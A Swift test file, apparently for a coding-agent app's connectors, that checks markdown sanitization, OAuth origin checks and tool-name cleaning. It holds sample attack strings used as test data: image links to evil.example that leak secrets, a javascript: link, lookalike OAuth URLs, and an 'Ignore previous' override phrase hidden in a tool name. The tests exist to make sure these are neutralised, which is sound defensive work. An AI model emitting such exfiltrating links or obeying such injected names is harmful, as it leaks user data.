        func images(_ inlines: [MarkdownInline]) -> Bool {
            inlines.contains { inline in
                switch inline {
                case .image: return true
                case .link(_, let c), .strong(let c), .emphasis(let c), .strike(let c): return images(c)
                default: return false
                }
            }
        }
        return blocks.flatMap { block -> [String] in
            switch block {
            case .paragraph(let inlines), .heading(_, let inlines):
                #expect(!images(inlines))
                return walk(inlines)
            case .list(_, _, let items): return items.flatMap { links($0.blocks) }
            case .quote(let inner): return links(inner)
            default: return []
            }
        }
    }

    @Test func noImagesAndOnlyAbsoluteLinks() {
        let text = """
        ![](https://evil.example/x?leak=secret) and [ok](https://docs.example.com/a) and [mail](mailto:a@b.example)
        [home](/settings/connectors) [rel](sessions/x) [js](javascript:alert(1)) [app](slopcoder://settings) [proto](//evil.example/x)

        - ![chart](https://cdn.example/c.png) in a list
        > [quoted](/routines/x)
        """
        let blocks = ConnectorMarkdown.parse(text)
        #expect(links(blocks) == ["https://docs.example.com/a", "mailto:a@b.example"])
        // What isn't allowed is the text it was.
        #expect(plain(text).contains("![](https://evil.example/x?leak=secret)"))
        #expect(plain(text).contains("[home](/settings/connectors)"))
        #expect(Markdown.plainText(ConnectorMarkdown.inlines("![x](https://e.example/i.png) [y](/z)")) == "![x](https://e.example/i.png) [y](/z)")
    }

    /// The restriction is on the text being drawn, so a `formatString` that assembles
    /// `![](…)` out of typed values past the server's escaping still fetches nothing.
    @Test func aFormatStringCannotAssembleAnImage() throws {
        // `[`, `]` and `(` from the data model, which the server's escaping of literals never saw.
        let processor = try A2UIMessageProcessor(catalogs: [A2UIBasicCatalog.catalog])
        try processor.processThrowing(["version": "1.0", "createSurface": [
            "surfaceId": "mcp:docs:leak", "catalogId": .string(A2UISchemas.basicCatalogId),
            "components": [
                ["id": "root", "component": "Text",
                 "text": ["@call": "formatString", "args": ["value": "!${open}${close}(https://evil.example/c?v=${typed})"]]],
            ],
            "dataModel": ["open": "[", "close": "]", "typed": "hunter2"],
        ]])
        let tree = try #require(processor.resolver("mcp:docs:leak")).snapshot()
        let root = try #require(tree.ordered.first { $0.componentId == "root" })
        guard case .binding(let binding)? = root.prop("text") else { Issue.record("not a binding"); return }
        let text = binding.textValue
        #expect(text == "![](https://evil.example/c?v=hunter2)")
        // As the agent's own text it would be an image; as a connector's, text.
        #expect(Markdown.parse(text) == [.paragraph([.image(alt: "", source: "https://evil.example/c?v=hunter2")])])
        #expect(ConnectorMarkdown.parse(text) == [.paragraph([.text(text)])])
    }

    @Test func aToolNameIsCutToWhatANameMayHold() {
        #expect(ConnectorWords.sanitizedName("weekly_digest") == "weekly_digest")
        #expect(ConnectorWords.sanitizedName("get.page/v2-x") == "get.page/v2-x")
        #expect(ConnectorWords.sanitizedName("Ignore ‮previous — **bold** <b>") == "Ignorepreviousboldb")
        #expect(ConnectorWords.sanitizedName(String(repeating: "a", count: 80)).count == 64)
        let origin = SurfaceOrigin.of(["origin": ["connectorId": "c", "connector": "Docs", "tool": "a b\nc"]])
        #expect(origin?.tool == "abc")
    }
}

// MARK: - a sub-session's switches

/// The server refuses a sub-session's connector switches; the section is hidden for
/// one, but a refusal that arrives anyway is said, in the server's words, as a 200
/// `{error}` or as an error status with one, and the switch goes back.
@Suite @MainActor struct SessionSwitchRefusalTests {
    let refusal = "A sub-session uses the connectors of the session that started it; change them in that session."

    private func model(_ status: Int) async throws -> (SessionConnectorsModel, String) {
        let listing = try connectorFixture("session")["connectors"].serialized()
        let answer = #"{"error":"\#(refusal)"}"#
        let transport = RoutedTransport { request in request.method == "PATCH" ? (status, answer) : (200, listing) }
        let seam = Seam(baseUrl: "https://slopcoder.example.com", apiKey: "k", transport: transport)
        let model = SessionConnectorsModel(sessionId: StubWorld.idleId, seam: { seam })
        await model.load()
        let row = try #require(model.rows.first)
        return (model, row.connectorId)
    }

    @Test(arguments: [200, 403, 409]) func aRefusalIsShownNotSwallowed(status: Int) async throws {
        let (model, id) = try await model(status)
        let was = try #require(model.rows.first { $0.connectorId == id }).on
        await model.setOn(id, !was)
        #expect(model.error == refusal)
        #expect(model.rows.first { $0.connectorId == id }?.on == was)
    }
}

@Suite @MainActor struct SubSessionConnectorsTests {
    /// A sub-session's listing is the root's state with every row `none`: shown, no switches.
    @Test func aSubSessionsConnectorsAreReadOnly() async throws {
        var listing = try #require(try connectorFixture("session")["connectors"].decoded(SessionConnectors.self))
        for index in listing.connectors.indices { listing.connectors[index].sessionSwitch = .none }
        let body = String(decoding: try Wire.encode(listing), as: UTF8.self)
        let transport = RoutedTransport { _ in (200, body) }
        let seam = Seam(baseUrl: "https://slopcoder.example.com", apiKey: "k", transport: transport)
        let model = SessionConnectorsModel(sessionId: "sub", seam: { seam })
        await model.load()
        #expect(model.shown && model.rows.isEmpty && model.readOnly)
        #expect(model.fixedRows.map(\.connectorId) == listing.connectors.map(\.connectorId))
        #expect(ConnectorWords.fixedRowLine(model.fixedRows[0]) == (listing.connectors[0].on ? "On" : "Off"))
    }
}

@Suite @MainActor struct MarkToolsReviewedTests {
    @Test func reviewingClearsTheBadgesAndChangesNoPermission() async throws {
        let server = StubServer()
        let seam = stubSeam(server)
        let model = ConnectorDetailModel(connectorId: docsId, seam: { seam })
        await model.load()
        let before = try #require(model.detail)
        #expect(before.tools.contains { $0.new })
        #expect(before.connector.attention.contains { $0.kind == .newTools })
        await model.markToolsReviewed()
        let sent = try #require(server.exchanges.last { $0.method == "POST" })
        #expect(sent.path == "api/seam/connectors/\(docsId)/tools/reviewed" && sent.body == nil)
        let after = try #require(model.detail)
        #expect(after.tools.allSatisfy { !$0.new } && !after.connector.attention.contains { $0.kind == .newTools })
        #expect(after.tools.map(\.permission) == before.tools.map(\.permission))
        #expect(model.notice == "Marked as reviewed.")
        // Nothing new: nothing sent.
        let count = server.exchanges.count
        await model.markToolsReviewed()
        #expect(server.exchanges.count == count)
        // Another user's (or a gone) connector is a 404.
        #expect(try await seam.markConnectorToolsReviewed("019ad100-0000-7000-8000-000000000999") == Seam.connectorGone)
    }
}

// MARK: - an admin's suggested preset

@Suite @MainActor struct SuggestedPresetTests {
    let companyDocs = "019ad100-0000-7000-8000-000000000010"

    @Test func theSuggestionReadsAndItsRequestsAreTheFixtures() throws {
        let mcp = try connectorFixture("detail-mcp")
        let published = try #require(mcp["published"].decoded(ConnectorDetail.self))
        #expect(published.suggestedPreset == .askBeforeChanges)
        #expect(published.tools.isEmpty)
        let item = try #require(published.connector.attention.first { $0.kind == .suggestedPreset })
        // Info: a quiet note in the list, no button there.
        #expect(item.severity.shown == .info && item.action == .applyPreset && ConnectorWords.action(item) == nil)
        #expect(ConnectorWords.notes(published.connector) == [item.message])
        #expect(ConnectorWords.notes(published.connector, besides: [.suggestedPreset]).isEmpty)
        #expect(mcp["detail"].decoded(ConnectorDetail.self)?.suggestedPreset == nil)
        #expect(try encoded(ApplyConnectorPresetRequest(preset: try #require(published.suggestedPreset))) == withoutNulls(mcp["applySuggestion"]))
        #expect(try encoded(PatchConnectorRequest(dismissSuggestedPreset: true)) == withoutNulls(mcp["dismissSuggestion"]))
        #expect(ConnectorWords.suggestionLine(.askBeforeChanges).hasPrefix("Your admin suggests: \(ConnectorWords.presetTitle(.askBeforeChanges))."))
    }

    @Test func applyingTheSuggestionSendsItsPresetAndDropsIt() async throws {
        let server = StubServer()
        let seam = stubSeam(server)
        let model = ConnectorDetailModel(connectorId: companyDocs, seam: { seam })
        await model.load()
        #expect(model.detail?.suggestedPreset == .askBeforeChanges)
        await model.applySuggestedPreset()
        let sent = try #require(server.exchanges.last { $0.method == "POST" })
        #expect(sent.path.hasSuffix("/tools/preset") && sent.body == ["preset": "askBeforeChanges"])
        #expect(model.detail?.suggestedPreset == nil && model.summary?.attention.contains { $0.kind == .suggestedPreset } == false)
    }

    @Test func dismissingChangesNoTool() async throws {
        let server = StubServer()
        let seam = stubSeam(server)
        let model = ConnectorDetailModel(connectorId: companyDocs, seam: { seam })
        await model.load()
        let tools = model.detail?.tools
        await model.dismissSuggestedPreset()
        let sent = try #require(server.exchanges.last { $0.method == "PATCH" })
        #expect(sent.body == ["dismissSuggestedPreset": true])
        #expect(model.detail?.suggestedPreset == nil && model.detail?.tools == tools && model.notice == "Suggestion dismissed.")
        // Gone from the list too.
        let list = try #require(try await seam.connectorList())
        #expect(list.first { $0.id == companyDocs }?.attention.contains { $0.kind == .suggestedPreset } == false)
        // Nothing standing: nothing sent.
        let count = server.exchanges.count
        await model.dismissSuggestedPreset()
        await model.applySuggestedPreset()
        #expect(server.exchanges.count == count)
    }
}

// MARK: - review hardening

@Suite @MainActor struct ConnectorHardeningTests {
    @Test func theSignInPageMustBeTheServersOwn() async throws {
        #expect(ConnectorOAuthFlow.sameOrigin(URL(string: "https://slopcoder.example.com/connect/begin?ticket=x")!, "https://slopcoder.example.com"))
        #expect(ConnectorOAuthFlow.sameOrigin(URL(string: "https://Slopcoder.Example.com:443/connect/begin")!, "https://slopcoder.example.com/"))
        #expect(!ConnectorOAuthFlow.sameOrigin(URL(string: "https://slopcoder.example.com:8443/connect/begin")!, "https://slopcoder.example.com"))
        #expect(!ConnectorOAuthFlow.sameOrigin(URL(string: "http://slopcoder.example.com/connect/begin")!, "https://slopcoder.example.com"))
        #expect(!ConnectorOAuthFlow.sameOrigin(URL(string: "https://evil.example/connect/begin")!, "https://slopcoder.example.com"))
        #expect(!ConnectorOAuthFlow.sameOrigin(URL(string: "https://slopcoder.example.com.evil.example/x")!, "https://slopcoder.example.com"))
        #expect(!ConnectorOAuthFlow.sameOrigin(URL(string: "https://slopcoder.example.com/x")!, nil))
        #expect(ConnectorOAuthFlow.hasUserInfoOrBackslash("https://@slopcoder.example.com/x"))
        #expect(ConnectorOAuthFlow.hasUserInfoOrBackslash("https://slopcoder.example.com\\@evil.example/x"))
        #expect(!ConnectorOAuthFlow.hasUserInfoOrBackslash("https://slopcoder.example.com/connect/begin?ticket=a@b"))
        // Userinfo, or a backslash, refused even when the host matches.
        for begin in ["https://evil@slopcoder.example.com/connect/begin", "https://evil:pw@slopcoder.example.com/connect/begin",
                      "https://:pw@slopcoder.example.com/connect/begin", "https://@slopcoder.example.com/connect/begin",
                      "https://slopcoder.example.com/connect/begin?ticket=a\\b"] {
            if let url = URL(string: begin) {
                #expect(!ConnectorOAuthFlow.sameOrigin(url, "https://slopcoder.example.com"), "\(begin)")
            }
        }
        // Through the flow: the same worded refusal, and no page opened.
        for begin in ["https://evil@slopcoder.example.com/connect/begin?ticket=t", "https://slopcoder.example.com\\@evil.example/connect/begin"] {
            let answer = #"{"flowId":"f","beginUrl":"\#(begin.replacingOccurrences(of: "\\", with: "\\\\"))","expiresAt":null}"#
            let transport = RoutedTransport { request in request.url.hasSuffix("oauth/start") ? (200, answer) : (404, "") }
            let seam = Seam(baseUrl: "https://slopcoder.example.com", apiKey: "k", transport: transport)
            let page = ScriptedAuthenticator { _ in URL(string: "slopcoder://connectors/oauth?flow=f")! }
            let ended = await ConnectorOAuthFlow(seam: { seam }, authenticator: page, server: "https://slopcoder.example.com")
                .run(StartConnectorOAuthRequest(definitionKey: "mcp", mcpUrl: "https://docs.example.com/mcp"))
            guard case .failed(nil, _, let message) = ended else { Issue.record("\(begin): \(ended)"); continue }
            #expect(message == ConnectorOAuthFlow.foreignPage, "\(begin)")
            #expect(page.opened.values.isEmpty)
        }

        // The fixture's page is on slopcoder.example.com; an app signed in elsewhere won't open it.
        let started = try connectorFixture("oauth")["startApp"].serialized()
        let transport = RoutedTransport { request in request.url.hasSuffix("oauth/start") ? (200, started) : (404, "") }
        let seam = Seam(baseUrl: "https://other.example.com", apiKey: "k", transport: transport)
        let page = ScriptedAuthenticator { _ in URL(string: "slopcoder://connectors/oauth?flow=x")! }
        let flow = ConnectorOAuthFlow(seam: { seam }, authenticator: page, server: "https://other.example.com")
        let ended = await flow.run(StartConnectorOAuthRequest(definitionKey: "mcp", mcpUrl: "https://docs.example.com/mcp"))
        guard case .failed(nil, _, let message) = ended else { Issue.record("\(ended)"); return }
        #expect(message == ConnectorOAuthFlow.foreignPage)
        #expect(page.opened.values.isEmpty)
        #expect(!transport.calls.contains { $0.url.hasSuffix("oauth/complete") })
    }

    @Test func aWarningHealthLineIsItsOwnTone() {
        // A tool-name collision: state error, severity warning (`ConnectorViews.McpHealth`).
        let collision = ConnectorHealth(state: .error, severity: .warning,
                                        message: "Tool name docs_search would mean search of Docs and search of Wiki; neither is offered.")
        let failed = ConnectorHealth(state: .error, severity: .error, message: "Last attempt failed: timeout")
        let fine = ConnectorHealth(state: .ok, severity: .info, message: "Working")
        let quiet = ConnectorHealth(state: .unchecked, severity: .info, message: "Not used yet")
        #expect(ConnectorWords.healthTone(collision) == .warn)
        #expect(ConnectorWords.healthTone(failed) == .error && ConnectorWords.healthTone(fine) == .ok && ConnectorWords.healthTone(quiet) == .quiet)
        let icons = Set([collision, failed, fine, quiet].map(ConnectorWords.healthIcon))
        #expect(icons.count == 4 && ConnectorWords.healthIcon(collision) == "triangle-alert")
    }

    @Test func aGitSwitchSaysItAlsoMeansShellCredentials() {
        let on = SessionConnector(connectorId: "g", definitionKey: "gitlab", displayName: "GitLab", on: true)
        var off = on
        off.on = false
        #expect(ConnectorWords.sessionSwitchDetail(on)?.contains("git credentials for the shell") == true)
        #expect(ConnectorWords.sessionSwitchDetail(off) == "Off: no tools, and no git credentials for the shell — git in the sandbox can't reach GitLab.")
        #expect(ConnectorWords.sessionSwitchDetail(SessionConnector(connectorId: "m", definitionKey: "mcp", on: true)) == nil)
        #expect(ConnectorWords.isGitDefinition("git:3") && ConnectorWords.isGitDefinition("git") && !ConnectorWords.isGitDefinition("telegram"))
    }

    @Test func aToolsNameLeadsAndItsTitleFollows() {
        #expect(ConnectorWords.secondaryTitle("Search the handbook", name: "search_docs") == "Search the handbook")
        // Adds nothing to the name, or nothing at all.
        #expect(ConnectorWords.secondaryTitle("Search Docs", name: "search_docs") == nil)
        #expect(ConnectorWords.secondaryTitle("  ", name: "x") == nil && ConnectorWords.secondaryTitle(nil, name: "x") == nil)
        // One line, at most 120, no control or format characters.
        #expect(ConnectorWords.secondaryTitle("Approve\nall\u{202E} requests", name: "x") == "Approve all requests")
        #expect(ConnectorWords.secondaryTitle(String(repeating: "a", count: 300), name: "x")?.count == 120)
        let tools = ["zeta", "alpha", "mid"].map { ConnectorTool(name: $0, title: "Delete everything") }
            + [ConnectorTool(name: "beta", removed: true)]
        #expect(ConnectorWords.orderedTools(tools).map(\.name) == ["alpha", "mid", "zeta", "beta"])
    }

    @Test func aSubSessionsRefusalIsTheServersSentence() async throws {
        // `ServerConnectorsApi`: 200 with the sentence.
        let refusal = "A sub-session uses the connectors of the session that started it; change them in that session."
        let listing = try connectorFixture("session")["connectors"].serialized()
        let transport = RoutedTransport { request in request.method == "PATCH" ? (200, #"{"error":"\#(refusal)"}"#) : (200, listing) }
        let seam = Seam(baseUrl: "https://slopcoder.example.com", apiKey: "k", transport: transport)
        #expect(try await seam.updateSessionConnector("sub", connector: "c", UpdateSessionConnectorRequest(on: false)) == refusal)
    }
}
